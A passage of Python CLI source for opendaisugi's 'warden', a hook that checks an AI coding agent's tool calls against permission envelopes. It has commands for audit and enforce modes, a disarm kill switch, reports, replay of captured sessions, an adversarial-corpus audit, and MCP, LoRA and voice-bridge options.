    except StateWriteRefused as exc:
        typer.echo(f"not registered: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    typer.echo(f"registered a starter envelope for {ws} → {path}")
    _warn_if_decomposition_unusable(decompose)
    typer.echo("REVIEW it before enforcing — it is a tight default, not a finished policy.")
    typer.echo("Then launch audit mode:")
    # A session's envelope is read only by a warden pinned to it.
    pin = f" --session {shlex.quote(session)}" if session else ""
    typer.echo(f'  claude --settings "$(daisugi warden settings --root {root}{pin})"')


class _ModeChoice(click.Choice):
    """``--mode audit|enforce``. The old name of audit mode gets one line
    that names the new one."""

    def convert(self, value, param, ctx):  # type: ignore[no-untyped-def]
        # typer's own exception type: typer renders it as a usage error.
        # click's would escape as a traceback.
        if value == "shadow":
            raise typer.BadParameter("'shadow' is now 'audit': use --mode audit")
        try:
            return super().convert(value, param, ctx)
        except click.BadParameter as exc:
            raise typer.BadParameter(exc.message) from None


@warden_app.command("check")
def warden_check_cmd(
    mode: str | None = typer.Option(
        None,
        "--mode",
        click_type=_ModeChoice(["audit", "enforce"]),
        show_default=False,
        help=(
            "audit = log what the envelope would deny and allow it; enforce = deny it. "
            "Without it, warden_mode in config.yaml decides (audit when unset). "
            "The standing rules (the warden's own files, the floor's config, secrets, "
            "the pane rule) deny in both modes."
        ),
    ),
    root: Path = _WARDEN_ROOT_OPT,
    fmt: str = typer.Option(
        "claude", "--format", help="Host contract: claude | pi | opencode | hermes | openclaw."
    ),
    verify_timeout: float = typer.Option(
        10.0,
        "--verify-timeout",
        help="Inner verifier budget in seconds; exceeding it DENIES "
        "(the host's outer timeout fails open, ours must not).",
    ),
) -> None:
    """Read one hook payload from stdin and emit the host's verdict contract.

    On the Claude Code path a deny is exit code 2 with the reason on stderr —
    the contract pinned by tests/test_hook_warden_contract.py. Prefer wiring
    hosts to ``python -m opendaisugi.warden`` (same behavior, faster import);
    this command exists for parity and manual testing.
    """
    import sys

    from opendaisugi.warden import effective_warden_mode, resolve_warden_mode, warden_and_contract

    # As run_argv does for the installed hook: the flag wins, else config.yaml.
    mode = effective_warden_mode(resolve_warden_mode(mode, root=root), root)
    try:
        raw = sys.stdin.buffer.read()
    except Exception:
        raw = b""
    out = warden_and_contract(
        raw,
        root=root,
        fmt=fmt,
        mode=mode,
        verify_timeout_s=verify_timeout,
    )
    if out.stdout:
        typer.echo(out.stdout)
    if out.stderr:
        typer.echo(out.stderr, err=True)
    raise typer.Exit(code=out.exit_code)


schemas_app = typer.Typer(
    name="schemas",
    help="The MCP tool schemas on file, which `warden register` checks mcp_rules against.",
    no_args_is_help=True,
)
warden_app.add_typer(schemas_app, name="schemas")


@schemas_app.command("import")
def warden_schemas_import_cmd(
    server: str = typer.Argument(..., help="The MCP server name, as in mcp__<server>__<tool>."),
    file: Path = typer.Argument(..., help="A tools/list result (JSON)."),
    root: Path = _WARDEN_ROOT_OPT,
) -> None:
    """Store a tools/list result as the schema of one MCP server."""
    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.mcp_schemas import import_schema, load_schemas

    try:
        path = import_schema(root, server, file)
    except (ValueError, StateWriteRefused) as exc:
        typer.echo(f"daisugi warden schemas import: {exc}", err=True)
        raise typer.Exit(code=2) from exc
    count = len(load_schemas(root).get(server, {}).get("tools", []))
    typer.echo(f"stored the schema of {server} ({count} tools) at {path}")


@schemas_app.command("list")
def warden_schemas_list_cmd(root: Path = _WARDEN_ROOT_OPT) -> None:
    """Print the schemas on file."""
    from opendaisugi.mcp_schemas import load_schemas

    schemas = load_schemas(root)
    if not schemas:
        typer.echo(
            "no schemas on file; import one with: "
            "daisugi warden schemas import <server> <tools-list.json>"
        )
        return
    for name, data in schemas.items():
        typer.echo(
            f"{name}  {len(data.get('tools', []))} tools  {root / 'schemas' / (name + '.json')}"
        )


@warden_app.command("register")
def warden_register_cmd(
    envelope_path: Path = typer.Argument(..., help="Envelope file (JSON or YAML)."),
    session: str | None = typer.Option(
        None,
        "--session",
        help="Bind to one session id, read only by a warden pinned to it with "
        "--session; omit to register the default envelope every unpinned "
        "call is checked against.",
    ),
    root: Path = _WARDEN_ROOT_OPT,
    parent: str | None = typer.Option(
        None,
        "--parent",
        help="Register a child of this session: the edge to it is proved first, "
        "and a refused edge registers nothing.",
    ),
) -> None:
    """Register the envelope the warden checks this session's calls against."""
    import yaml
    from pydantic import ValidationError

    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.models import Envelope
    from opendaisugi.warden import register_envelope

    try:
        envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
    except ValidationError as exc:
        # One line, and nothing is registered. A number that is not finite
        # (NaN, .inf) is one of these: models.non_finite_error.
        why = "; ".join(
            ".".join(str(p) for p in e["loc"]) + ": " + e["msg"] if e["loc"] else e["msg"]
            for e in exc.errors()
        )
        typer.echo(f"not registered: {envelope_path} is not a valid envelope: {why}", err=True)
        raise typer.Exit(code=1) from exc
    from opendaisugi.models import opaque_unrecognized

    unchecked = opaque_unrecognized(envelope)
    if unchecked:
        typer.echo(
            f"envelope declares {len(unchecked)} item(s) nothing can check: "
            f"{', '.join(unchecked)}. Give each an expr, name a word (keep_unchanged), "
            "or set enforce: false.",
            err=True,
        )
        raise typer.Exit(code=2)
    _lint_mcp_rules(envelope, root)
    if parent is not None:
        envelope = _proved_child(envelope, session=session, parent=parent, root=root)
    try:
        path = register_envelope(envelope, session_id=session, root=root)
    except StateWriteRefused as exc:
        typer.echo(f"not registered: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    typer.echo(f"registered {'session ' + session if session else 'default'} envelope → {path}")


def _lint_mcp_rules(envelope: Any, root: Path) -> None:
    """``warden register``: refuse an mcp_rules entry the schemas or the regex
    rule reject (exit 2, nothing registered); print a note for a server with no
    schema on file (MP-5, MP-8)."""
    from opendaisugi.mcp_rules import rule_lint
    from opendaisugi.mcp_schemas import load_schemas

    rules = envelope.permissions.mcp_rules
    if not rules:
        return
    refusals, notes = rule_lint(rules, load_schemas(root), envelope.permissions)
    for note in notes:
        typer.echo(note, err=True)
    if refusals:
        for line in refusals:
            typer.echo(f"not registered: {line}", err=True)
        raise typer.Exit(code=2)


def _proved_child(envelope: Any, *, session: str | None, parent: str, root: Path) -> Any:
    """``warden register --parent``: the child as it registers once the edge
    from ``parent`` is proved, or a one-line refusal and exit 1."""
    from opendaisugi import tree
    from opendaisugi.hook import _safe_session_id
    from opendaisugi.warden import _envelopes_dir

    def refuse(why: str) -> None:
        typer.echo(f"not registered: {why}", err=True)
        raise typer.Exit(code=1)

    if not parent:
        refuse("--parent needs a session id")
    if not session:
        refuse("--parent needs --session; the starter names the child's session")
    assert session is not None
    if not tree.valid_session(session):
        refuse(f"the child's session id {json.dumps(session)} is not one the tree takes")
    if (_envelopes_dir(root) / f"{_safe_session_id(session)}.json").exists():
        refuse(f"session {session} is registered already")
    penv = tree.load_registered(parent, root)
    res = tree.edge_ok(penv, envelope)
    if not res.holds:
        refuse(f"the edge from {parent} to {session} is refused: {'; '.join(res.reasons)}")
    assert penv is not None and res.child is not None
    return res.child.model_copy(update={"parent_envelope": penv.id})


@warden_app.command("disarm")
def warden_disarm_cmd(root: Path = _WARDEN_ROOT_OPT) -> None:
    """Kill switch: the warden allows everything until re-armed.

    Deliberately requires no allowed tool call — run it from any shell if
    an over-denying warden has locked an agent up.
    """
    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.warden import disarm

    try:
        marker = disarm(root)
    except StateWriteRefused as exc:
        typer.echo(f"warden NOT disarmed: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    typer.echo(f"warden DISARMED (marker: {marker}) — `daisugi warden arm` to re-enable")


@warden_app.command("arm")
def warden_arm_cmd(root: Path = _WARDEN_ROOT_OPT) -> None:
    """Remove the disarm marker; the warden resumes evaluating calls."""
    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.warden import arm

    try:
        arm(root)
    except StateWriteRefused as exc:
        typer.echo(f"warden NOT armed: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    typer.echo("warden armed")


@warden_app.command("status")
def warden_status_cmd(
    root: Path = _WARDEN_ROOT_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show armed/disarmed state, the verdict mode, and the registered envelopes.

    The mode is the EFFECTIVE one across both a machine-global hook
    (~/.claude/settings.json, what `daisugi install` writes) and a
    directory-scoped one (./.claude/settings.json, what `daisugi start`
    writes) — the stricter of the two, since Claude Code fires every hook
    that exists and a call is allowed only if every firing hook allows it.
    Reading just one would risk showing "mode: audit" while a cwd-scoped
    enforce hook is actually denying calls.
    """
    from opendaisugi._state_files import refused_paths
    from opendaisugi.config import effective_hook_mode, hook_source_label
    from opendaisugi.warden import _envelopes_dir, is_disarmed, resolve_warden_mode

    armed = not is_disarmed(root)
    try:
        cwd = Path.cwd()
    except OSError:
        # A deleted launch directory must not crash `warden status` — fall back
        # to the global-only view (== home, so the cwd-hook check is a no-op).
        cwd = Path.home()
    eff = effective_hook_mode(home=Path.home(), cwd=cwd)
    if eff.mode:
        mode, source = eff.mode, hook_source_label(eff)
    else:
        mode, source = resolve_warden_mode(None, root=root), "config"
    d = _envelopes_dir(root)
    envelopes = sorted(e.stem for e in d.glob("*.json")) if d.exists() else []
    # A hook whose program is gone fails on every call: an enforce hook then
    # denies them all. Say so on stderr, whatever the output format.
    from opendaisugi.config import missing_hook_programs, missing_hook_warning

    settings_files = [Path.home() / ".claude" / "settings.json"]
    if cwd / ".claude" / "settings.json" != settings_files[0]:
        settings_files.append(cwd / ".claude" / "settings.json")
    gone = [
        missing_hook_warning(f, prog, hook_mode)
        for f in settings_files
        for prog, hook_mode in missing_hook_programs(f)
    ]
    from opendaisugi.config import stale_mode_hooks, stale_mode_warning

    gone += [stale_mode_warning(f) for f in settings_files if stale_mode_hooks(f)]
    dialect = _warden_dialect_status(root, mode)
    hints = _rename_hints()
    # Each path the warden refuses to read, with the fix (GR-R-8); the key and
    # the lines appear only when there is one.
    refused = refused_paths(root)
    from opendaisugi.fence_notice import unconfined_notice

    unconfined_line = unconfined_notice(root)
    open_files = bool(unconfined_line)
    if json_output:
        body: dict[str, Any] = {
            "armed": armed,
            "mode": mode,
            "mode_source": source,
            "envelopes": envelopes,
            "dialect": dialect,
        }
        if refused:
            body["refused"] = refused
        if open_files:
            body["unconfined"] = True
        typer.echo(json.dumps(body))
        for line in gone + hints:
            typer.echo(line, err=True)
        return
    # "unknown": a warden hook in a form this CLI does not read. It may enforce.
    shown = "unknown warden hook" if mode == "unknown" else mode
    typer.echo(f"warden: {'armed' if armed else 'DISARMED'} · mode: {shown} ({source})")
    if not envelopes:
        typer.echo("no envelopes registered — enforce mode would deny everything")
    for e in envelopes:
        typer.echo(f"  envelope: {e}")
    for line in refused:
        typer.echo(f"refused: {line}")
    typer.echo(_warden_dialect_line(dialect))
    if open_files:
        typer.echo(unconfined_line)
    for line in hints:
        typer.echo(line)
    for line in gone:
        typer.echo(line, err=True)


def _rename_hints() -> list[str]:
    """Lines for state that still carries a name from before the rename: the
    old data directory and each old config key. `daisugi install` moves them."""
    from opendaisugi.config import stale_config_keys

    data = data_home()
    out: list[str] = []
    if (data / "gate").is_dir() and not (data / "warden").exists():  # names-ok: old dir
        out.append(
            f"found {data}/gate from before the rename: run daisugi install to move it"  # names-ok: old dir
        )
    for old, new in stale_config_keys(data / "config.yaml"):
        out.append(f"config: unknown key {old} (now {new})")
    return out


def _warden_dialect_status(root: Path, mode: str = "audit") -> dict:
    """The system dialect as the warden uses it: its hash, the pin config.yaml
    names, whether the words are enforced and why, and the calls a word would
    deny. ``mode`` is the warden's verdict mode (SG-9)."""
    from opendaisugi.dialect import DIALECT_HASH
    from opendaisugi.warden import _configured_dialect_pin, word_would_deny

    pin = _configured_dialect_pin(root)
    if pin is not None and pin != DIALECT_HASH:
        state, source = "mismatch", "pin"
    elif pin is not None:
        state, source = "enforced", "pin"
    elif mode == "enforce":
        state, source = "enforced", "warden_mode"
    else:
        state, source = "audit", "none"
    return {
        "hash": DIALECT_HASH,
        "pin": pin,
        "mode": state,
        "source": source,
        "word_would_deny": word_would_deny(root=root),
    }


def _warden_dialect_line(d: dict) -> str:
    if d["mode"] == "mismatch":
        head = (
            f"dialect {d['hash']}: pin mismatch: {d['pin']} is not this build's {d['hash']}; "
            f"pin is from an earlier dialect; set dialect_enforce: {d['hash']} or remove it"
        )
    elif d["source"] == "pin":
        head = f"dialect {d['hash']}: enforced (pinned)"
    elif d["mode"] == "enforced":
        head = f"dialect {d['hash']}: enforced (warden mode enforce)"
    else:
        head = f"dialect {d['hash']}: audit (warden mode audit)"
    return f"{head} · word would-denies: {d['word_would_deny']}"


@warden_app.command("report")
def warden_report_cmd(
    session: str | None = typer.Option(None, "--session"),
    root: Path = _WARDEN_ROOT_OPT,
    as_json: bool = typer.Option(False, "--json", help="Emit the full report as JSON."),
) -> None:
    """Summarize the audit log: what an enforcing warden would have denied."""
    import json as _json

    from opendaisugi.warden import audit_report

    rep = audit_report(root=root, session_id=session)
    if as_json:
        typer.echo(_json.dumps(rep, indent=2))
        return
    typer.echo(
        f"calls={rep['calls']} allowed={rep['allowed']} "
        f"would_deny={rep['would_deny']} "
        f"false_positive_candidates={len(rep['false_positive_candidates'])} "
        f"word_would_deny={rep['word_would_deny']}"
    )
    for r in rep["denied"]:
        fp = " [FP-candidate]" if r in rep["false_positive_candidates"] else ""
        typer.echo(f"  DENY{fp} {r.get('tool_name')} {r.get('detail', '')!r}: {r.get('reason')}")
    for r in rep["word_denied"]:
        for line in r["word_audit"]:
            typer.echo(f"  WORD {r.get('tool_name')} {r.get('detail', '')!r}: {line}")


@warden_app.command("replay")
def warden_replay_cmd(
    captures_jsonl: Path = typer.Argument(..., help="A passive-capture session file."),
    envelope_path: Path = typer.Option(
        ..., "--envelope", help="Envelope to evaluate against (JSON/YAML)."
    ),
    as_json: bool = typer.Option(False, "--json", help="Emit the full report as JSON."),
) -> None:
    """Replay a captured session through the warden offline (nothing executes).

    The envelope-tuning loop: run this against real captured sessions and
    adjudicate the would-denies before trusting --mode enforce.
    """
    import json as _json

    import yaml

    from opendaisugi.models import Envelope
    from opendaisugi.warden import replay_captures

    envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
    rep = replay_captures(captures_jsonl, envelope)
    if as_json:
        typer.echo(_json.dumps(rep, indent=2))
        return
    typer.echo(
        f"calls={rep['calls']} allowed={rep['allowed']} "
        f"would_deny={rep['would_deny']} "
        f"false_positive_candidates={len(rep['false_positive_candidates'])}"
    )
    for r in rep["denied"]:
        fp = " [FP-candidate]" if r in rep["false_positive_candidates"] else ""
        typer.echo(f"  DENY{fp} {r.get('tool_name')} {r.get('detail', '')!r}: {r.get('reason')}")


@warden_app.command("settings")
def warden_settings_cmd(
    enforce: bool = typer.Option(
        False,
        "--enforce",
        help="Emit enforce-mode settings (default is audit: the envelope only logs; the standing rules still deny).",
    ),
    root: Path = _WARDEN_ROOT_OPT,
    fmt: str = typer.Option("claude", "--format"),
    session: str | None = typer.Option(
        None,
        "--session",
        help="Pin the warden to this registered session's envelope, ignoring "
        "the session id in each payload — authorization must not key on "
        "caller-influenceable input.",
    ),
    claude_ask: bool = typer.Option(
        False,
        "--claude-ask",
        help="Let Claude Code ask: a line the warden cannot read, or a call the envelope does not cover, shows Claude Code's own prompt instead of a deny. The claude format only.",
    ),
) -> None:
    """Print the Claude Code hooks-settings JSON that wires in the warden.

    Usage: ``claude --settings "$(daisugi warden settings)"`` for audit mode,
    add ``--enforce`` for the one-flag flip to protection. Add ``--session``
    to pin which registered envelope is checked, so a forged payload session
    id cannot select a more permissive one.
    """
    from opendaisugi.warden import warden_settings_json

    typer.echo(
        warden_settings_json(
            mode="enforce" if enforce else "audit",
            root=root,
            fmt=fmt,
            session=session,
            claude_ask=claude_ask,
        )
    )


@warden_app.command("audit")
def warden_audit_cmd(
    as_json: bool = typer.Option(False, "--json", help="Emit the full report as JSON."),
) -> None:
    """Run the deterministic adversarial corpus and report both error rates.

    The same suite that checks merges (`tests/test_adversarial.py`), runnable
    by anyone: attack-denial rate, false-positive rate (with the known,
    budgeted FPs called out), per-category breakdown, and the comparison arms
    (no warden / literal-glob matching / this warden). Exactly reproducible —
    the corpus is content-addressed.
    """
    import json as _json

    from opendaisugi.adversarial import compare_arms, run_deterministic_corpus

    rep = run_deterministic_corpus()
    rep["arms"] = compare_arms()
    if as_json:
        typer.echo(_json.dumps(rep, indent=2))
        return
    typer.echo(f"corpus {rep['corpus_hash']}")
    typer.echo(
        f"attacks denied: {rep['attacks_denied']}/{rep['attacks_total']} "
        f"(rate {rep['attack_denial_rate']:.2f})"
    )
    typer.echo(
        f"benign false positives: {rep['benign_false_positives']}/{rep['benign_total']} "
        f"(rate {rep['false_positive_rate']:.2f}; "
        f"all {rep['known_false_positives']} are known/budgeted="
        f"{rep['benign_false_positives'] == rep['known_false_positives']})"
    )
    if rep["unexpected_allowed_attacks"]:
        typer.echo(f"  !! ATTACKS ALLOWED: {rep['unexpected_allowed_attacks']}")
    typer.echo("by category (denied/total):")
    for cat, c in sorted(rep["by_category"].items()):
        typer.echo(f"  {cat:22} {c['denied']}/{c['attacks']}")
    typer.echo("arms (attack_denial / false_positive):")
    for arm, m in rep["arms"].items():
        typer.echo(f"  {arm:16} {m['attack_denial_rate']:.2f} / {m['false_positive_rate']:.2f}")


@warden_app.command("serve")
def warden_serve_cmd(
    root: Path = _WARDEN_ROOT_OPT,
    captures_root: Path | None = typer.Option(
        None,
        "--captures-root",
        help="Mirror allowed calls into this captures root. Fixed at start: "
        "a request never names one.",
    ),
) -> None:
    """Run the resident warden in the foreground (Ctrl-C to stop).

    Hooks installed by `daisugi install` try this server first and fall
    back to a cold in-process warden when it is not running. Verdicts are the
    same either way; only latency differs (~0.7 s cold, milliseconds warm).
    """
    import signal

    from opendaisugi.warden_server import SOCK_NAME, WardenAlreadyServed, probe, serve

    sock = root / SOCK_NAME
    busy = f"warden: a resident warden already answers on {sock}; stop it first"
    if probe(sock) == "live":
        typer.echo(busy, err=True)
        raise typer.Exit(1)
    typer.echo(f"warden: serving on {sock} (Ctrl-C to stop)", err=True)

    def _on_sigterm(_signum: int, _frame: object) -> None:
        # Unwinds serve(), which removes the socket on the way out.
        raise SystemExit(0)

    # Unlike SIGINT, a SIGTERM ignored at start is not kept ignored: a Go
    # program cannot see that it was, and all three servers stop alike.
    signal.signal(signal.SIGTERM, _on_sigterm)
    try:
        serve(root, captures_root=captures_root)
    except KeyboardInterrupt:
        typer.echo("", err=True)
    except WardenAlreadyServed:
        typer.echo(busy, err=True)
        raise typer.Exit(1) from None


@warden_app.command("proposals")
def warden_proposals_cmd(
    root: Path = _WARDEN_ROOT_OPT,
    as_json: bool = typer.Option(False, "--json", help="Emit proposals as a JSON array."),
) -> None:
    """List recorded envelope-edit proposals (`opendaisugi.ask.propose`).

    A proposal is a file, nothing more — nobody applies it automatically.
    This command only makes what's pending visible.
    """
    import json as _json

    from opendaisugi.ask import PROPOSALS

    d = root / PROPOSALS
    proposals: list[dict] = []
    if d.exists():
        for p in sorted(d.glob("*.json")):
            try:
                body = _json.loads(p.read_text(encoding="utf-8"))
            except (OSError, ValueError):
                continue
            if isinstance(body, dict):
                proposals.append(body)

    if as_json:
        typer.echo(_json.dumps(proposals, indent=2))
        return
    if not proposals:
        typer.echo("(no pending proposals)")
        return
    for p in proposals:
        typer.echo(
            f"{p.get('id', '?')}  [{p.get('kind', '?')}]  scope={p.get('scope', '?')}  "
            f"expires={p.get('expiresAt', '?')}"
        )
        if p.get("kind") == "command":
            # The refused call, who asked, and the rule.
            typer.echo(
                f"    {p.get('toolName', '?')} in {p.get('cwd', '?')}: {p.get('detail', '')}"
            )
            typer.echo(
                f"    pane {p.get('pane') or '?'}, session {p.get('sessionId') or '?'}; "
                f"refused: {p.get('rule', '?')}"
            )
            typer.echo(f"    allow it once: daisugi warden approve {p.get('id', '?')}")


@warden_app.command("approve")
def warden_approve_cmd(
    proposal_id: str = typer.Argument(..., help="The proposal id the refusal named (cmd-...)."),
    root: Path = _WARDEN_ROOT_OPT,
) -> None:
    """Refused: a refused call is allowed only from the owner's phone.

    The owner's ruling (O35): approvals come only from the
    owner's phone tap, on the call's card. No process on the box approves,
    this command included; the coppice server writes the approval for the
    phone.
    """
    typer.echo(OWNER_ONLY_APPROVAL, err=True)
    raise typer.Exit(1)


OWNER_ONLY_APPROVAL = (
    "a refused call is allowed only from the owner's phone: open the floor there "
    "and tap Allow on its card. No command on the box approves."
)


_EXTRA_MISSING = (
    "{what} needs the [{extra}] extra, which this install does not have. "
    "From a clone: uv tool install --force '.[{extra}]' (or pip install '.[{extra}]')."
)


@mcp_app.command("serve")
def mcp_serve_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="Model used for envelope generation.",
    ),
    mcp_lean: bool = typer.Option(
        False,
        "--mcp-lean",
        help="Serve minimal token-efficient tool schemas (also DAISUGI_MCP_LEAN=1).",
    ),
) -> None:
    """Serve openDaisugi tools over MCP stdio.

    Exposes envelope_for, find_pathway, verify_plan, list_pathways,
    and pathway_stats. Requires the [mcp] extra.
    """
    try:
        # mcp_server imports mcp lazily, so import it here to fail early.
        import mcp.server.fastmcp  # noqa: F401

        from opendaisugi.mcp_server import serve
    except ImportError as e:
        typer.echo(_EXTRA_MISSING.format(extra="mcp", what="The MCP server"), err=True)
        raise typer.Exit(1) from e
    from opendaisugi import Daisugi

    serve(Daisugi(model=model, data_dir=data_dir), lean=mcp_lean)


_PASS_THROUGH = {"allow_extra_args": True, "ignore_unknown_options": True}


@lora_app.command(
    "train",
    context_settings={**_PASS_THROUGH, "allow_interspersed_args": False, "help_option_names": []},
)
def lora_train_cmd(ctx: typer.Context) -> None:
    """Train a LoRA adapter (python -m opendaisugi.lora.train's arguments).

    The base model is --base-model, else the choice `daisugi models use`
    recorded in --data-dir, else the default for this hardware (MC-R-6).
    It runs here when torch, transformers, peft, trl and datasets import,
    else in the train pack (`daisugi pack install train`).
    OPENDAISUGI_LORA_TRAIN=pack always uses the pack."""
    import importlib.util

    from opendaisugi.lora import train as trainer
    from opendaisugi.pack.worker import flag_value

    args = list(ctx.args)
    if "--help" in args or "-h" in args:
        trainer._build_parser().print_help()
        raise typer.Exit(code=0)
    data_dir = Path(flag_value(args, "--data-dir") or DEFAULT_DATA_DIR)
    if flag_value(args, "--base-model") is None:
        from opendaisugi.hardware import detect_voice_hardware
        from opendaisugi.model_catalog import base_model

        args = ["--base-model", base_model(data_dir, detect_voice_hardware()), *args]
    mods = ("torch", "transformers", "peft", "trl", "datasets")
    here = all(importlib.util.find_spec(m) is not None for m in mods)
    if here and os.environ.get("OPENDAISUGI_LORA_TRAIN") != "pack":
        raise typer.Exit(code=trainer.main(args))
    raise typer.Exit(code=_pm().lora_train(_pack_ctx(data_dir), args))


@lora_app.command("export")
def lora_export_cmd(
    output: Path = typer.Argument(..., help="Output JSONL file."),
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    fmt: str = typer.Option(
        "alpaca",
        "--format",
        help="Output format: alpaca (instruction/input/output) or chat (messages).",
    ),
    days: int | None = typer.Option(
        None,
        "--days",
        help="Only include traces from the last N days. Omit for all time.",
    ),
    min_task_chars: int = typer.Option(
        10,
        "--min-task-chars",
        help="Skip traces with tasks shorter than this many characters.",
    ),
    system_prompt: str | None = typer.Option(
        None,
        "--system-prompt",
        help="System prompt injected into chat-format examples.",
    ),
) -> None:
    """Emit (task → envelope JSON) pairs from the journal as JSONL for fine-tuning."""
    import time

    from opendaisugi.lora.dataset import emit_jsonl

    if fmt not in ("alpaca", "chat"):
        typer.echo(f"Unknown format {fmt!r}; expected 'alpaca' or 'chat'.", err=True)
        raise typer.Exit(code=2)

    since = None if days is None else time.time() - days * 86_400
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    stats = emit_jsonl(
        journal,
        output,
        format=fmt,  # type: ignore[arg-type]
        since=since,
        min_task_chars=min_task_chars,
        system_prompt=system_prompt,
    )
    typer.echo(
        json.dumps(
            {
                "total": stats.total,
                "written": stats.written,
                "skipped_empty_task": stats.skipped_empty_task,
                "skipped_load_error": stats.skipped_load_error,
                "output_path": stats.output_path,
                "format": fmt,
            },
            indent=2,
        )
    )


@tiers_app.command("stats")
def tiers_stats_cmd(
    data_dir: Path = typer.Option(data_home(), "--data-dir"),
    days: int = typer.Option(30, "--days", help="Rollup window (days)."),
    json_output: bool = typer.Option(False, "--json", help="Emit stats as JSON."),
) -> None:
    """Show per-tier call counts, estimated tokens, and pathway hit rate."""
    from opendaisugi.accounting import tier_stats
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    stats = tier_stats(journal, window_days=days)
    if json_output:
        from dataclasses import asdict

        typer.echo(json.dumps(asdict(stats), indent=2))
        return
    typer.echo(f"window: last {stats.window_days}d")
    typer.echo(f"total traces: {stats.total}")
    for tier in ("tier0", "tier1", "tier2"):
        count = stats.by_tier.get(tier, 0)
        tokens = stats.estimated_tokens.get(tier, 0)
        typer.echo(f"  {tier}: {count} call(s)  ~{tokens:,} est tokens")
    typer.echo(f"estimated tokens total: ~{stats.estimated_tokens_total:,}")
    typer.echo(f"pathway hit rate: {stats.pathway_hit_rate:.1%}")
    if stats.by_tier1_provider:
        typer.echo("tier1 breakdown:")
        for name, count in sorted(stats.by_tier1_provider.items(), key=lambda kv: -kv[1]):
            typer.echo(f"  {name}: {count}")


DEFAULT_DATA_DIR = data_home()


def _tilde(path: Path) -> str:
    """Show a path under the home directory as ``~/...``."""
    try:
        return "~/" + str(path.resolve().relative_to(Path.home()))
    except ValueError:
        return str(path)


def _check_llm_flag(llm: str | None) -> None:
    """Refuse an --llm value that names no backend, in one line, exit 2.
    The old name litellm gets its own line that names api."""
    if llm is None or llm in {"api", "claude-code"}:
        return
    from opendaisugi.llm import RENAMED_BACKEND, RENAMED_BACKEND_TEXT

    if llm == RENAMED_BACKEND:
        typer.echo(RENAMED_BACKEND_TEXT, err=True)
    else:
        typer.echo(f"Invalid --llm value {llm!r}. Must be 'api' or 'claude-code'.", err=True)
    raise typer.Exit(code=2)


_AGENTS = ("claude", "sprig")
_AGENT_HELP = "The runtime of agentic steps: claude (claude -p) or sprig."
_TOKENS_HELP = "Token budget of each agentic step's delegation tree (default: none)."
_TURNS_HELP = "Turn budget of each agentic step's delegation tree (default: none)."


def _check_budget(tokens: int | None, turns: int | None) -> None:
    """Refuse a budget that is not a whole number from 0 to 2**53, in one
    line, exit 2."""
    for name, v in (("--tokens", tokens), ("--turns", turns)):
        if v is not None and not 0 <= v <= 2**53:
            typer.echo(f"Error: {name} must be a whole number from 0 to 2**53.", err=True)
            raise typer.Exit(code=2)


def _check_agent(agent: str) -> None:
    """Refuse an --agent value that names no runtime, in one line, exit 2."""
    if agent not in _AGENTS:
        typer.echo(f"Invalid --agent {agent!r}; choose from {list(_AGENTS)}.", err=True)
        raise typer.Exit(code=2)


def _echo_resolved(data_dir: Path) -> None:
    """One stderr line that says what daisugi resolved, so no state stays hidden."""
    from opendaisugi import console
    from opendaisugi.llm import resolve_backend
    from opendaisugi.warden import is_disarmed, resolve_warden_mode

    root = data_dir / "warden"
    warden = "disarmed" if is_disarmed(root) else resolve_warden_mode(None, root=root)
    console.note(f"backend: {resolve_backend()} · warden: {warden} · data: {_tilde(data_dir)}")


voice_app = typer.Typer(
    name="voice",
    help="The voice bridge. Record anywhere, transcribe on this box, land the text in a pane.",
    no_args_is_help=True,
)
app.add_typer(voice_app, name="voice", hidden=True)


def _parse_minutes(spec: str) -> float:
    """Parse a duration like 30m or 2h into a count of minutes.

    A bare number with no letter suffix is read as minutes.
    """
    spec = spec.strip().lower()
    if spec.endswith("m"):
        return float(spec[:-1])
    if spec.endswith("h"):
        return float(spec[:-1]) * 60.0
    return float(spec)


_MAX_ARM_MINUTES = 7 * 24 * 60.0


def _validated_arm_minutes(for_: str) -> float:
    """Parse and bound a --for value, or exit 1 with a plain sentence.

    A value must parse, then must be finite, strictly positive, and at
    most 7 days. inf, nan, and any value large enough to overflow a wall
    clock timestamp are all rejected here, before a grant file is ever
    written.
    """
    import math

    try:
        minutes = _parse_minutes(for_)
    except ValueError as exc:
        typer.echo(
            f"--for must be a number of minutes, or end with m or h, for example 30m "
            f"or 2h. Got {for_!r}.",
            err=True,
        )
        raise typer.Exit(code=1) from exc
    if not math.isfinite(minutes) or not (0 < minutes <= _MAX_ARM_MINUTES):
        typer.echo(
            f"--for must be a positive number of minutes, up to 7 days. Got {for_!r}.",
            err=True,
        )
        raise typer.Exit(code=1)
    return minutes


@voice_app.command("serve")
def voice_serve_cmd(
    host: str = typer.Option("127.0.0.1", "--host", help="Bind address."),
    port: int = typer.Option(7477, "--port", help="Bind port."),
    listen: str = typer.Option(
        None,
        "--listen",
        help="host:port for the tailnet, for example 0.0.0.0:7477. Needs a token file.",
    ),
    token_file: Path = typer.Option(
        None, "--token-file", help="Defaults to the coppice web token file."
    ),
    tls_cert: Path = typer.Option(None, "--tls-cert", help="TLS certificate file."),
    tls_key: Path = typer.Option(None, "--tls-key", help="TLS private key file."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Run the voice bridge. It answers GET /health, POST /transcribe, and POST /deliver."""
    from opendaisugi.config import load_config
    from opendaisugi.exceptions import FloorNotAvailable
    from opendaisugi.voice import server as voice_server
    from opendaisugi.voice.engines import EngineUnavailable, UnknownEngine

    if listen:
        host_part, sep, port_part = listen.partition(":")
        if not sep or not port_part.isdigit():
            typer.echo(
